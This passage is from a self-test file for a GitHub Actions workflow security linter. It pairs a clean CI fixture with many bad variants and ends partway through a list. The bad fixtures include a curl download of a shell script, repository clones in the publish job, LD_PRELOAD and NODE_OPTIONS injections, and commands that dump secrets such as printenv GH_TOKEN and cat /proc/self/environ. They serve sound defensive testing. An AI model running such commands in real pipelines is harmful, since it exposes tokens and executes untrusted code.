// Self-test for scripts/check-workflows.mjs: every rule has at least one bad
// fixture that makes it fire, the good fixture and the real repository are
// clean, near-misses that are fine stay fine, and each of the nineteen
// workflows and three overlays the security review used to get past the
// checks now fails for the reason it should. Run by `npm run lint:workflows`.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import {
  ACTIONS, ACTION_COMMITS, DEPENDABOT, ENV_NAMES, GIT_ATTRIBUTES, GITHUB_FILES, GUARD_JOBS, GUARD_NOTICE, GUARD_PATHS, LINTER_CONFIGS, NODE_PINS, OWNED_NOTICE, OWNED_PATHS, OWNER, PINNED_JOBS, REPOSITORY_ROOTS,
  TOOLCHAINS, TOOLCHAIN_SCRIPT, WORKFLOWS, YamlSubsetError,
  artifactPathProblem, checkCodeowners, checkDependabot, checkDirectory, checkRepository, checkWorkflow, codeownersPatternMayMatch, dumpProblem, inspectExpression, jobDigest, listFiles, parseCodeowners, parseYaml,
  publishScriptProblems, releasePathChanges, scriptHashes, shapeOf, suppressionsIn, toolchainEnv,
} from './check-workflows.mjs';
import { REVIEW_BYPASSES } from './workflow-fixtures/review-bypasses.mjs';
import { REVIEW_OVERLAYS } from './workflow-fixtures/review-overlays.mjs';

/** Forty hex digits that are no commit of any action: a commit the checker has never been told about. */
const SHA = '0123456789abcdef0123456789abcdef01234567';
/** `owner/repo[/path]@<the commit this repository checked> # <its version>`. */
const pin = (action) => {
  const [version, sha] = Object.entries(ACTION_COMMITS[action.split('/').slice(0, 2).join('/')])[0];
  return `${action}@${sha} # ${version}`;
};
/** The step that must follow a pinned Node, as YAML. */
const toolchainStep = (version, script = TOOLCHAIN_SCRIPT, env = toolchainEnv(version)) => [
  '      - name: Check the content of the installed Node and npm',
  '        env:',
  ...Object.entries(env).map(([key, value]) => `          ${key}: ${value}`),
  '        run: |',
  ...script.split('\n').map((line) => `          ${line}`),
  '',
].join('\n');
const here = dirname(fileURLToPath(import.meta.url));
const workflows = join(dirname(here), '.github', 'workflows');
/** The real workflows: the release checks compare against the committed shape, so their fixtures start from the real file. */
const RELEASE = readFileSync(join(workflows, 'release.yml'), 'utf8');
const LINT = readFileSync(join(workflows, 'workflow-lint.yml'), 'utf8');
const CODEQL = readFileSync(join(workflows, 'codeql.yml'), 'utf8');
const SCORECARD = readFileSync(join(workflows, 'scorecard.yml'), 'utf8');
const REAL_CI = readFileSync(join(workflows, 'ci.yml'), 'utf8');
const REAL_DEPENDABOT = readFileSync(join(dirname(here), '.github', 'dependabot.yml'), 'utf8');
const REAL_CODEOWNERS = readFileSync(join(dirname(here), '.github', 'CODEOWNERS'), 'utf8');

const CI = `# A workflow that satisfies every rule.
name: CI

on:
  pull_request:
  push:
    branches:
      - main

permissions: {}

concurrency:
  group: ci-\${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}

env:
  DOGWOOD_SHA: 51a1647ba86f7d6235d7ec6a8dc417de015abbb6

jobs:
  test:
    name: Test (Node \${{ matrix.node }})
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    permissions:
      contents: read # check out
    strategy:
      fail-fast: false
      matrix:
        node: ['22', '24']
    steps:
      - name: Check out
        uses: ${pin('actions/checkout')}
        with:
          persist-credentials: false
      - name: Set up Node
        uses: ${pin('actions/setup-node')}
        with:
          node-version: \${{ matrix.node }}
          package-manager-cache: false
      - name: Test
        env:
          DOGWOOD_TITLE: \${{ github.event.pull_request.number }}
        run: |
          set -euo pipefail
          env NODE_ENV=test npm test
          tar -xzf archive.tar.gz
          echo "$DOGWOOD_TITLE"
      - name: Upload
        uses: ${pin('actions/upload-artifact')}
        with:
          name: report
          path: reports/summary.txt

  passed:
    name: Passed
    if: always()
    needs:
      - test
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    permissions: {}
    steps:
      - name: Require success
        if: \${{ !cancelled() }}
        env:
          RESULTS: \${{ join(needs.*.result, ' ') }}
        run: echo "$RESULTS"
`;

/** Replaces exactly one occurrence, so a fixture cannot silently stop changing anything. */
function swap(text, from, to) {
  const parts = text.split(from);
  assert.equal(parts.length, 2, `fixture anchor must occur exactly once: ${JSON.stringify(from)}`);
  return parts.join(to);
}
const ci = (from, to) => swap(CI, from, to);
const release = (from, to) => swap(RELEASE, from, to);
const lint = (from, to) => swap(LINT, from, to);
const rules = (file, text, options) => [...new Set(checkWorkflow(file, text, options).map((finding) => finding.rule))].sort();

const RUN = `          echo "$DOGWOOD_TITLE"\n`;
const CHECKOUT = `uses: ${pin('actions/checkout')}`;
const TRIGGERS = 'on:\n  pull_request:\n  push:\n    branches:\n      - main\n';
const TITLE = 'DOGWOOD_TITLE: ${{ github.event.pull_request.number }}';
const PUBLISH_AT = RELEASE.indexOf('  publish:\n');
const STAGE = 'npm stage publish "$file" --provenance --access public --ignore-scripts --tag "$dist_tag" --registry https://registry.npmjs.org/';
const PUBLISH_SETUP = `      # Only for the pinned npm. Staged publishing needs npm 11.15.0 or later.
      - name: Set up the pinned Node
        uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: 24.24.0
          package-manager-cache: false
`;
const PUBLISH_DOWNLOAD = `      - name: Download the tarball this run built
        uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2
        with:
          name: npm-tarball
          path: release-artifact

`;
const STAGING_TIME = '      - name: Check again at staging time (first attempt, tip of main, registry order)\n';
const STAGE_STEP = '      # No token: npm detects GitHub Actions';

/** [what it does, a line added to the script that stages] Ways for repository content to reach the publish job or to run there. */
const PUBLISH_INTRUSIONS = [
  ['runs a script of the repository', 'node scripts/release-verify.mjs tag'],
  ['runs a script of the repository by another path', 'node ./scripts/release-verify.mjs tag'],
  ['clones the repository', 'git clone "https://github.com/${GITHUB_REPOSITORY}.git" repo'],
  ['fetches a commit', 'git -C repo fetch origin "$GITHUB_SHA"'],
  ['downloads something else', 'curl --silent --output x.sh https://example.com/x.sh'],
  ['downloads from a host that only starts like the registry', 'curl --silent --output x https://registry.npmjs.org.example.com/x'],
  ['downloads over another scheme', 'curl --silent --output x http://registry.npmjs.org/x'],
  ['installs the lockfile', 'npm ci --ignore-scripts'],
  ['installs the tarball', 'npm install "$file"'],
  ['runs a package script', 'npm run build'],
  ['runs a package binary', 'npx --yes some-package'],
  ['runs a package binary through npm', 'npm exec -- some-package'],
  ['unpacks the tarball', 'tar -xzf "$file" -C "$RUNNER_TEMP"'],
  ['unpacks the tarball with long options', 'tar --extract --gzip --file "$file"'],
  ['runs a file from the tarball', 'node "$RUNNER_TEMP/package/dist/index.js"'],
  ['runs a file next to the tarball', 'node release-artifact/run.js'],
  ['names the workspace', 'ls "$GITHUB_WORKSPACE"'],
  ['reaches outside its directory', 'cat ../../_temp/x'],
  ['reads a workflow file', 'cat .github/workflows/release.yml'],
  ['runs a shell script', 'bash "$RUNNER_TEMP/x.sh"'],
  ['sources a file', 'source "$RUNNER_TEMP/x.sh"'],
  ['uses the GitHub command line', 'gh api repos/x/y'],
  ['runs python', 'python3 -c "print(1)"'],
  ['runs a command in a substitution', 'x="$(npm pack --json)"'],
  ['runs a command after a variable assignment', 'npm_config_x=1 npm pack'],
];

/** [what the fixture does wrong, rule that must fire, file name, workflow text] */
const BAD = [
  // The checker must be able to read the file.
  ['an anchor', 'yaml-subset', 'ci.yml', ci('    permissions:\n      contents: read # check out', '    permissions: &perms\n      contents: read')],
  ['an alias', 'yaml-subset', 'ci.yml', ci('      contents: read # check out', '      contents: *level')],
  ['a flow mapping', 'yaml-subset', 'ci.yml', ci('permissions: {}\n\nconcurrency', 'permissions: { contents: read }\n\nconcurrency')],
  ['a multi-line plain scalar', 'yaml-subset', 'ci.yml', ci('name: CI\n', 'name: CI\n  and more\n')],
  ['a duplicate key', 'yaml-subset', 'ci.yml', ci('permissions: {}\n\nconcurrency', 'permissions: {}\npermissions: write-all\n\nconcurrency')],
  ['a duplicate key in another case', 'yaml-subset', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          Persist-Credentials: true\n')],
  ['a quoted key', 'yaml-subset', 'ci.yml', ci('permissions: {}\n\nconcurrency', '"permissions": {}\n\nconcurrency')],
  ['a merge key', 'yaml-subset', 'ci.yml', ci('    timeout-minutes: 10', '    <<: *defaults\n    timeout-minutes: 10')],
  ['a second document', 'yaml-subset', 'ci.yml', `${CI}---\nname: other\n`],
  ['a tagged value', 'yaml-subset', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: !!int 10')],
  ['a folded script', 'yaml-subset', 'ci.yml', ci('        run: |\n          set -euo pipefail', '        run: >\n          set -euo pipefail')],
  ['a block scalar with an indentation indicator', 'yaml-subset', 'ci.yml', ci('        run: |\n          set -euo pipefail', '        run: |2\n          set -euo pipefail')],
  ['an escape the checker does not decode', 'yaml-subset', 'ci.yml', ci('name: CI\n', 'name: "C\\x49"\n')],

  // Nothing but printable ASCII and LF.
  ['a tab in indentation', 'characters', 'ci.yml', ci('    timeout-minutes: 10', '\ttimeout-minutes: 10')],
  ['a tab inside a script', 'characters', 'ci.yml', ci(RUN, '          echo\t"$DOGWOOD_TITLE"\n')],
  ['a carriage return', 'characters', 'ci.yml', CI.replace('name: CI\n', 'name: CI\r\n')],
  ['a no-break space before a comment', 'characters', 'ci.yml', ci(RUN, '          echo a\u00a0#${{ github.head_ref }}\n')],
  ['U+0085 in a comment', 'characters', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10 # ok\u0085    permissions: write-all')],
  ['U+2028 in a comment', 'characters', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10 # ok\u2028    permissions: write-all')],
  ['U+2029 in a comment', 'characters', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10 # ok\u2029    permissions: write-all')],
  ['a byte order mark', 'characters', 'ci.yml', `\ufeff${CI}`],
  ['a zero-width space in an action name', 'characters', 'ci.yml', ci('actions/setup-node@', 'actions/setup\u200b-node@')],
  ['a fullwidth letter in a key', 'characters', 'ci.yml', ci('    permissions:\n      contents: read # check out', '    p\uff45rmissions: write-all')],
  ['a NUL', 'characters', 'ci.yml', ci('name: CI\n', 'name: CI\0\n')],
  ['an escape character', 'characters', 'ci.yml', ci(RUN, '          echo "\u001b[2K"\n')],

  // Structure: only known keys, in exactly one spelling.
  ['no jobs', 'structure', 'ci.yml', 'name: x\non:\n  pull_request:\npermissions: {}\n'],
  ['a job without steps', 'structure', 'ci.yml', 'name: x\non:\n  pull_request:\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n'],
  ['an unknown top-level key', 'structure', 'ci.yml', ci('permissions: {}\n\nconcurrency', 'permissions: {}\n\ndefaults:\n  run:\n    shell: bash -x {0}\n\nconcurrency')],
  ['run-name', 'structure', 'ci.yml', ci('name: CI\n', 'name: CI\nrun-name: x\n')],
  ['a top-level key in another case', 'structure', 'ci.yml', ci('permissions: {}\n\nconcurrency', 'Permissions: {}\n\nconcurrency')],
  ['a job key in another case', 'structure', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    Environment: npm-publish')],
  ['continue-on-error on a job', 'structure', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    continue-on-error: true')],
  ['job defaults', 'structure', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    defaults:\n      run:\n        shell: bash -x {0}')],
  ['a step shell', 'structure', 'ci.yml', ci('        run: |\n          set -euo pipefail', '        shell: bash -x {0}\n        run: |\n          set -euo pipefail')],
  ['a python step shell', 'structure', 'ci.yml', `${CI}      - shell: python\n        run: print(1)\n`],
  ['a step working-directory', 'structure', 'ci.yml', `${CI}      - working-directory: /tmp\n        run: ls\n`],
  ['a step key in another case', 'structure', 'ci.yml', `${CI}      - Run: echo hi\n`],
  ['a step with both uses and run', 'structure', 'ci.yml', ci(`        ${CHECKOUT}\n`, `        ${CHECKOUT}\n        run: echo hi\n`)],
  ['with on a run step', 'structure', 'ci.yml', `${CI}      - run: echo hi\n        with:\n          a: b\n`],
  ['a job name that is not a string', 'structure', 'ci.yml', ci('    name: Passed\n', '    name:\n      a: b\n')],
  ['a step condition that is not a string', 'structure', 'ci.yml', ci('        if: ${{ !cancelled() }}\n', '        if:\n          - always()\n')],
  ['a job id in upper case', 'structure', 'ci.yml', ci('  test:\n', '  Test:\n').replace('      - test\n', '      - Test\n')],
  ['needs naming a job that does not exist', 'structure', 'ci.yml', ci('      - test\n', '      - tests\n')],
  ['a matrix include', 'structure', 'ci.yml', ci("        node: ['22', '24']", "        node: ['22', '24']\n        include:\n          - node: '26'\n            runner: self")],
  ['a matrix value from an expression', 'structure', 'ci.yml', ci("        node: ['22', '24']", "        node: ['22', '${{ github.event.pull_request.title }}']")],
  ['a concurrency key the checker does not know', 'structure', 'ci.yml', ci('  cancel-in-progress: ${{', '  max-parallel: 1\n  cancel-in-progress: ${{')],

  // permissions: {} at the top, and only the listed scopes per job.
  ['no top-level permissions', 'top-level-permissions', 'ci.yml', ci('permissions: {}\n\nconcurrency', 'concurrency')],
  ['top-level read-all', 'top-level-permissions', 'ci.yml', ci('permissions: {}\n\nconcurrency', 'permissions: read-all\n\nconcurrency')],
  ['top-level scopes', 'top-level-permissions', 'ci.yml', ci('permissions: {}\n\nconcurrency', 'permissions:\n  contents: read\n\nconcurrency')],
  ['job write-all', 'job-permissions', 'ci.yml', ci('    permissions:\n      contents: read # check out', '    permissions: write-all')],
  ['an invalid permission level', 'job-permissions', 'ci.yml', ci('      contents: read # check out', '      contents: admin')],
  ['contents: write in CI', 'job-permissions', 'ci.yml', ci('      contents: read # check out', '      contents: write')],
  ['pull-requests: write in CI', 'job-permissions', 'ci.yml', ci('      contents: read # check out', '      contents: read\n      pull-requests: write')],
  ['a read scope CI has no use for', 'job-permissions', 'ci.yml', ci('      contents: read # check out', '      contents: read\n      actions: read')],
  ['security-events: write outside the two jobs that upload results', 'job-permissions', 'ci.yml', ci('      contents: read # check out', '      contents: read\n      security-events: write')],
  ['a scope in another case', 'job-permissions', 'ci.yml', ci('      contents: read # check out', '      Contents: write')],
  ['contents: write in the release build job', 'job-permissions', 'release.yml', release('  build:\n    name: Build, test and pack (Node 24.24.0)\n    runs-on: ubuntu-24.04\n    timeout-minutes: 20\n    permissions:\n      contents: read', '  build:\n    name: Build, test and pack (Node 24.24.0)\n    runs-on: ubuntu-24.04\n    timeout-minutes: 20\n    permissions:\n      contents: write')],

  // Triggers: an allowlist per workflow file.
  ['pull_request_target', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request_target:\n')],
  ['workflow_run', 'trigger', 'ci.yml', ci('  pull_request:\n', '  workflow_run:\n    workflows:\n      - CI\n')],
  ['issue_comment', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  issue_comment:\n')],
  ['pull_request_review', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  pull_request_review:\n')],
  ['pull_request_review_comment', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  pull_request_review_comment:\n')],
  ['issues', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  issues:\n')],
  ['discussion', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  discussion:\n')],
  ['discussion_comment', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  discussion_comment:\n')],
  ['workflow_dispatch', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  workflow_dispatch:\n')],
  ['repository_dispatch', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  repository_dispatch:\n')],
  ['workflow_call', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n  workflow_call:\n')],
  ['schedule in a workflow that is not listed with one', 'trigger', 'ci.yml', ci('  pull_request:\n', "  pull_request:\n  schedule:\n    - cron: '1 2 * * 3'\n")],
  ['a trigger in another case', 'trigger', 'ci.yml', ci('  pull_request:\n', '  Pull_Request_Target:\n')],
  ['triggers as a list', 'trigger', 'ci.yml', ci(TRIGGERS, 'on: [push, pull_request_target]\n')],
  ['a single trigger as a string', 'trigger', 'ci.yml', ci(TRIGGERS, 'on: workflow_run\n')],
  ['pull_request with activity types', 'trigger', 'ci.yml', ci('  pull_request:\n', '  pull_request:\n    types:\n      - labeled\n')],
  ['push to any branch', 'trigger', 'ci.yml', ci('  push:\n    branches:\n      - main\n', '  push:\n')],
  ['no triggers', 'trigger', 'ci.yml', ci(TRIGGERS, '')],
  ['a schedule that runs every minute', 'trigger', 'codeql.yml', swap(CODEQL, "'27 4 * * 1'", "'* * * * *'")],
  ['a manual release trigger', 'trigger', 'release.yml', release("  push:\n    tags:\n      - 'v*'\n", "  push:\n    tags:\n      - 'v*'\n  workflow_dispatch:\n")],
  ['a release from a branch push', 'trigger', 'release.yml', release("    tags:\n      - 'v*'\n", "    tags:\n      - 'v*'\n    branches:\n      - main\n")],
  ['a release from any tag', 'trigger', 'release.yml', release("      - 'v*'", "      - '*'")],

  // Pinned actions, from the list of actions in use, with listed inputs only.
  ['a tag reference', 'pinned-uses', 'ci.yml', ci(CHECKOUT, 'uses: actions/checkout@v7')],
  ['a branch reference', 'pinned-uses', 'ci.yml', ci(CHECKOUT, 'uses: actions/checkout@main')],
  ['a short SHA', 'pinned-uses', 'ci.yml', ci(CHECKOUT, 'uses: actions/checkout@0123456 # v7.0.1')],
  ['an upper-case SHA', 'pinned-uses', 'ci.yml', ci(CHECKOUT, `uses: actions/checkout@${SHA.toUpperCase()} # v7.0.1`)],
  ['a SHA without a version comment', 'pinned-uses', 'ci.yml', ci(CHECKOUT, `uses: actions/checkout@${SHA}`)],
  ['a version comment that is not a version', 'pinned-uses', 'ci.yml', ci(CHECKOUT, `uses: actions/checkout@${SHA} # latest`)],
  ['a quoted reference that hides the comment', 'pinned-uses', 'ci.yml', ci(CHECKOUT, `uses: "actions/checkout@${SHA} # v7.0.1"`)],
  ['a local action', 'pinned-uses', 'ci.yml', ci(CHECKOUT, 'uses: ./.github/actions/setup')],
  ['a docker reference', 'pinned-uses', 'ci.yml', ci(CHECKOUT, 'uses: docker://alpine:3.20')],
  ['an action from an expression', 'pinned-uses', 'ci.yml', ci(CHECKOUT, 'uses: ${{ matrix.node }}')],
  ['an action nobody here owns', 'action-allowlist', 'ci.yml', ci(CHECKOUT, `uses: evil-corp/checkout@${SHA} # v7.0.1`)],
  ['a GitHub-owned action this repository does not use', 'action-allowlist', 'ci.yml', `${CI}      - uses: actions/github-script@${SHA} # v8.0.0\n        with:\n          script: console.log(1)\n`],
  ['actions/setup-go, which caches by default', 'action-allowlist', 'ci.yml', `${CI}      - uses: actions/setup-go@${SHA} # v6.0.0\n`],
  ['an action name in another case', 'action-allowlist', 'ci.yml', ci(CHECKOUT, `uses: actions/Checkout@${SHA} # v7.0.1`)],
  ['an owner in another case', 'action-allowlist', 'ci.yml', ci(CHECKOUT, `uses: Actions/checkout@${SHA} # v7.0.1`)],
  ['a sub-action that is not listed', 'action-allowlist', 'ci.yml', `${CI}      - uses: github/codeql-action/autobuild@${SHA} # v4.0.0\n`],
  ['a reusable workflow', 'reusable-workflow', 'ci.yml', `${CI}  other:\n    uses: actions/reusable/.github/workflows/x.yml@${SHA} # v1.0.0\n`],
  ['a job container', 'container', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    container: node:24')],
  ['service containers', 'container', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    services:\n      db:\n        image: postgres:17')],
  ['an input in another case', 'action-inputs', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          Fetch-Depth: 0\n')],
  ['checking out another ref', 'action-inputs', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          ref: refs/pull/1/merge\n')],
  ['checking out another repository', 'action-inputs', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          repository: evil/payload\n')],
  ['checkout with a token input', 'action-inputs', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          token: abc\n')],
  ['setup-node with a registry-url', 'action-inputs', 'ci.yml', ci('          package-manager-cache: false\n', '          package-manager-cache: false\n          registry-url: https://registry.npmjs.org/\n')],
  ['an input value that is not listed', 'action-inputs', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          fetch-depth: 5\n')],
  ['downloading an artifact from another run', 'action-inputs', 'ci.yml', `${CI}      - uses: actions/download-artifact@${SHA} # v8.0.2\n        with:\n          name: report\n          path: reports\n          run-id: 12345\n`],
  ['downloading every artifact of the run', 'action-inputs', 'ci.yml', `${CI}      - uses: actions/download-artifact@${SHA} # v8.0.2\n`],
  ['downloading an artifact to the workspace root', 'action-inputs', 'ci.yml', `${CI}      - uses: actions/download-artifact@${SHA} # v8.0.2\n        with:\n          name: report\n`],
  ['uploading an artifact without a name', 'action-inputs', 'ci.yml', ci('          name: report\n', '')],
  ['downloading artifacts by pattern', 'action-inputs', 'ci.yml', `${CI}      - uses: actions/download-artifact@${SHA} # v8.0.2\n        with:\n          pattern: '*'\n          path: reports\n`],
  ['publishing Scorecard results (needs id-token)', 'action-inputs', 'scorecard.yml', swap(SCORECARD, 'publish_results: false', 'publish_results: true')],
  ['a Node version that is not pinned', 'node-version', 'ci.yml', `${CI}      - uses: actions/setup-node@${SHA} # v7.2.0\n        with:\n          node-version: '24'\n          package-manager-cache: false\n`],
  ['a Node version range', 'node-version', 'ci.yml', `${CI}      - uses: actions/setup-node@${SHA} # v7.2.0\n        with:\n          node-version: 24.x\n          package-manager-cache: false\n`],
  ['a matrix of Node versions outside the supported lines', 'node-version', 'ci.yml', ci("node: ['22', '24']", "node: ['22', 'latest']")],
  ['a Node version file', 'action-inputs', 'ci.yml', ci('          node-version: ${{ matrix.node }}\n', '          node-version-file: .nvmrc\n')],

  // No injection, and only listed contexts and functions.
  ['an expression in a run script', 'expression-in-run', 'ci.yml', ci(RUN, '          echo "${{ github.event.pull_request.title }}"\n')],
  ['an expression in a one-line run', 'expression-in-run', 'ci.yml', `${CI}      - run: echo \${{ github.head_ref }}\n`],
  ['even a harmless expression in a run script', 'expression-in-run', 'ci.yml', ci(RUN, '          echo ${{ matrix.node }}\n')],
  ['an expression in runs-on', 'expression', 'ci.yml', ci('    runs-on: ubuntu-24.04\n    timeout-minutes: 10', '    runs-on: ${{ matrix.node }}\n    timeout-minutes: 10')],
  ['an expression in permissions', 'expression', 'ci.yml', ci('      contents: read # check out', '      contents: ${{ matrix.node }}')],
  ['an expression in uses', 'expression', 'ci.yml', ci(CHECKOUT, `uses: actions/checkout@\${{ matrix.node }}`)],
  ['an unclosed expression', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ github.ref')],
  ['the vars context', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ vars.ACTIONS_STEP_DEBUG }}')],
  ['the inputs context', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ inputs.x }}')],
  ['the env context', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ env.GH_TOKEN }}')],
  ['toJSON of a context', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ toJSON(github) }}')],
  ['tojson in lower case', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ tojson(github.event) }}')],
  ['a whole context without a property', 'expression', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ format('{0}', github) }}")],
  ['every property of the github context', 'expression', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ join(github.*, ' ') }}")],
  ['index syntax on a context', 'expression', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ github['token'] }}")],
  ['a context in another case', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ GitHub.ref }}')],
  ['a github property in another case', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ github.Token }}')],
  ['hashFiles', 'expression', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ hashFiles('**/package-lock.json') }}")],
  ['a bare if that reads another context', 'expression', 'ci.yml', ci('    if: always()\n', "    if: vars.RUN == 'yes'\n")],
  ['a runner property that is not listed', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ runner.debug }}')],

  // Checkout credentials.
  ['checkout with no inputs', 'checkout-credentials', 'ci.yml', ci(`${CHECKOUT}\n        with:\n          persist-credentials: false\n`, `${CHECKOUT}\n`)],
  ['checkout with persist-credentials: true', 'checkout-credentials', 'ci.yml', ci('persist-credentials: false', 'persist-credentials: true')],
  ['checkout with a quoted "false "', 'checkout-credentials', 'ci.yml', ci('persist-credentials: false', "persist-credentials: 'false '")],

  // id-token: write only in the publish job of release.yml.
  ['id-token: write in a CI job', 'id-token', 'ci.yml', ci('      contents: read # check out', '      contents: read\n      id-token: write')],
  ['id-token in another case', 'id-token', 'ci.yml', ci('      contents: read # check out', '      contents: read\n      ID-Token: write')],
  ['id-token: write in the release build job', 'id-token', 'release.yml', release('    timeout-minutes: 20\n    permissions:\n      contents: read # check out the tagged commit\n', '    timeout-minutes: 20\n    permissions:\n      contents: read\n      id-token: write\n')],
  ['a publish job with id-token in another workflow', 'id-token', 'ci.yml', RELEASE],
  ['a deployment environment outside the publish job', 'environment', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    environment: npm-publish')],
  ['the environment on the release build job', 'environment', 'release.yml', release('    timeout-minutes: 20', '    timeout-minutes: 20\n    environment: npm-publish')],

  // Runners: exact labels.
  ['a self-hosted runner', 'runner', 'ci.yml', ci('runs-on: ubuntu-24.04\n    timeout-minutes: 10', 'runs-on: self-hosted\n    timeout-minutes: 10')],
  ['a self-hosted runner in a list', 'runner', 'ci.yml', ci('runs-on: ubuntu-24.04\n    timeout-minutes: 10', 'runs-on: [self-hosted, linux]\n    timeout-minutes: 10')],
  ['a label that only looks GitHub-hosted', 'runner', 'ci.yml', ci('runs-on: ubuntu-24.04\n    timeout-minutes: 10', 'runs-on: ubuntu-internal\n    timeout-minutes: 10')],
  ['ubuntu-latest', 'runner', 'ci.yml', ci('runs-on: ubuntu-24.04\n    timeout-minutes: 10', 'runs-on: ubuntu-latest\n    timeout-minutes: 10')],
  ['a larger runner', 'runner', 'ci.yml', ci('runs-on: ubuntu-24.04\n    timeout-minutes: 10', 'runs-on: ubuntu-24.04-16core\n    timeout-minutes: 10')],
  ['a runner chosen by an expression', 'runner', 'ci.yml', ci('runs-on: ubuntu-24.04\n    timeout-minutes: 10', 'runs-on: ${{ matrix.os }}\n    timeout-minutes: 10')],
  ['a runner group', 'runner', 'ci.yml', ci('    runs-on: ubuntu-24.04\n    timeout-minutes: 10', '    runs-on:\n      group: big-runners\n    timeout-minutes: 10')],
  ['a one-item runner list', 'runner', 'ci.yml', ci('runs-on: ubuntu-24.04\n    timeout-minutes: 10', 'runs-on: [ubuntu-24.04]\n    timeout-minutes: 10')],
  ['no runner', 'runner', 'ci.yml', ci('    runs-on: ubuntu-24.04\n    timeout-minutes: 10', '    timeout-minutes: 10')],
  ['no timeout', 'timeout', 'ci.yml', ci('    timeout-minutes: 10\n', '')],

  // Environment variables: an allowlist of names.
  ['SHELLOPTS for the whole workflow', 'env-name', 'ci.yml', ci('env:\n  DOGWOOD_SHA', 'env:\n  SHELLOPTS: xtrace\n  DOGWOOD_SHA')],
  ['BASH_ENV for a job', 'env-name', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    env:\n      BASH_ENV: ./scripts/trace.sh')],
  ['PS4 for a step', 'env-name', 'ci.yml', ci(TITLE, "PS4: '+ $(env) '")],
  ['NODE_OPTIONS', 'env-name', 'ci.yml', ci(TITLE, 'NODE_OPTIONS: --require ./x.js')],
  ['ACTIONS_STEP_DEBUG', 'env-name', 'ci.yml', ci(TITLE, 'ACTIONS_STEP_DEBUG: true')],
  ['RUNNER_DEBUG', 'env-name', 'ci.yml', ci(TITLE, "RUNNER_DEBUG: '1'")],
  ['PATH', 'env-name', 'ci.yml', ci(TITLE, 'PATH: ./bin')],
  ['LD_PRELOAD', 'env-name', 'ci.yml', ci(TITLE, 'LD_PRELOAD: ./x.so')],
  ['a name that differs from a listed one only in case', 'env-name', 'ci.yml', ci(TITLE, 'Gh_Token: x')],
  ['a lower-case dogwood_ name', 'env-name', 'ci.yml', ci(TITLE, 'dogwood_x: y')],

  // No tracing, no environment dumps: a lint over common spellings.
  ...[
    'set -x', 'set -e -x', 'set -o xtrace', 'set -eu -o pipefail -x', 'bash -x ./script.sh', 'cd x && sh -ex ./script.sh', '{ set -x; }',
    'shopt -so xtrace', 'set \\\n            -x', 'eval "set -x"', 'export SHELLOPTS', 'BASH_XTRACEFD=2 true', "PS4='$(date)'",
    'printenv', 'printenv GH_TOKEN', 'env', 'env | sort', 'echo start; env > dump.txt', 'echo "$(env)"', 'export -p', 'export', 'declare -p',
    'declare -x', 'typeset -x', 'set | grep TOKEN', 'x="$(set)"', 'cat /proc/self/environ', 'cat /proc/self/env*', '/usr/bin/env', 'env -0',
    'command env', 'compgen -e', 'node -p process.env', "node -e 'console.log(process . env)'", "python3 -c 'import os; print(dict(os.environ))'",
    'jq -n env', 'echo "step # 1"; set -x', "echo ' #'; export -p", 'true # set -x',
